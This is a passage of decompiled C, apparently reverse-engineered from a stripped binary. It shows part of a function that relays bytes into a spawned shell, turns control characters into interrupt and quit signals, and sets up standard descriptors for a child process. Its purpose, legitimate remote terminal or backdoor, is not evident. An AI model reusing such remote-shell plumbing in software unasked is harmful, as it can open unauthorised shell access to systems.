      if (0x1fff < (int)local_2410) {
        local_2410 = 0x2000;
      }
      if (*(int *)(DAT_0001f3d0 + 0x1eacc) < 0) {
        if (-1 < *(int *)(DAT_0001f470 + 0x1f9cc)) {
          write(*(int *)(DAT_0001f470 + 0x1f9cc),acStack_3411 + 1);
        }
      }
      else {
        pcVar14 = acStack_3411;
        pcVar18 = pcVar14 + local_2410;
        do {
          pcVar14 = pcVar14 + 1;
          cVar1 = *pcVar14;
          if (cVar1 == '\x03') {
            signal_shell(2);
          }
          else if (cVar1 == '\x1c') {
            signal_shell(3);
          }
          else {
            *(char *)((int)&local_2308 + iVar5) = cVar1;
            iVar5 = iVar5 + 1;
          }
        } while (pcVar18 != pcVar14);
        if (0 < iVar5) {
          write(*(undefined4 *)(DAT_0001f3d4 + 0x1eb2c),&local_2308,iVar5);
        }
      }
    }
    break;
  case 0x25:
LAB_0001e604:
    close_shell();
    break;
  case 0x26:
    if ((int)local_2410 < 1) {
      return;
    }
    if ((*(int *)(DAT_0001f390 + 0x1e6fc) < 0) && (-1 < *(int *)(DAT_0001f394 + 0x1e710))) {
      if (acStack_3411[1] == '\x03') {
        uVar21 = 0x1c;
      }
      else {
        if (acStack_3411[1] != '\x02') goto LAB_0001e724;
        uVar21 = 3;
      }
      local_2308 = CONCAT31(local_2308._1_3_,uVar21);
      write(*(int *)(DAT_0001f394 + 0x1e710),&local_2308,1,auStack_2028);
    }
    else {
LAB_0001e724:
      signal_shell(acStack_3411[1]);
    }
  }
  return;
code_r0x0001f824:
  FUN_0004f3ec();
  FUN_0004f240(puVar17[-0x155],0);
  FUN_0004f240(puVar17[-0x150],1);
  FUN_0004f240(puVar17[-0x150],2);
  close(puVar17[-0x155]);
  close(puVar17[-0x154]);
  close(puVar17[-0x151]);
  close(puVar17[-0x150]);
  if (2 < param_3) {
    close(param_3);
  }
  iVar5 = DAT_0001f464;
  puVar17 = (undefined4 *)(DAT_0001f464 + 0x1f888);
  FUN_000454d8(*(undefined4 *)(DAT_0001f464 + 0x1f8ac),*(undefined4 *)(DAT_0001f464 + 0x1f8b0),1);
  FUN_000454d8(*(undefined4 *)(iVar5 + 0x1f8b4),*(undefined4 *)(iVar5 + 0x1f8b8),1);
  FUN_0004a760(*(undefined4 *)(iVar5 + 0x1f89c),*(undefined4 *)(iVar5 + 0x1f8a0),
               *(undefined4 *)(iVar5 + 0x1f8a8),0);
  FUN_0004a760(*puVar17,*(undefined4 *)(iVar5 + 0x1f88c),*(undefined4 *)(iVar5 + 0x1f8a8),0);
  FUN_0004f1fc(0x7f);
LAB_0001f8cc:
  close_shell();
  goto LAB_0001e744;
}
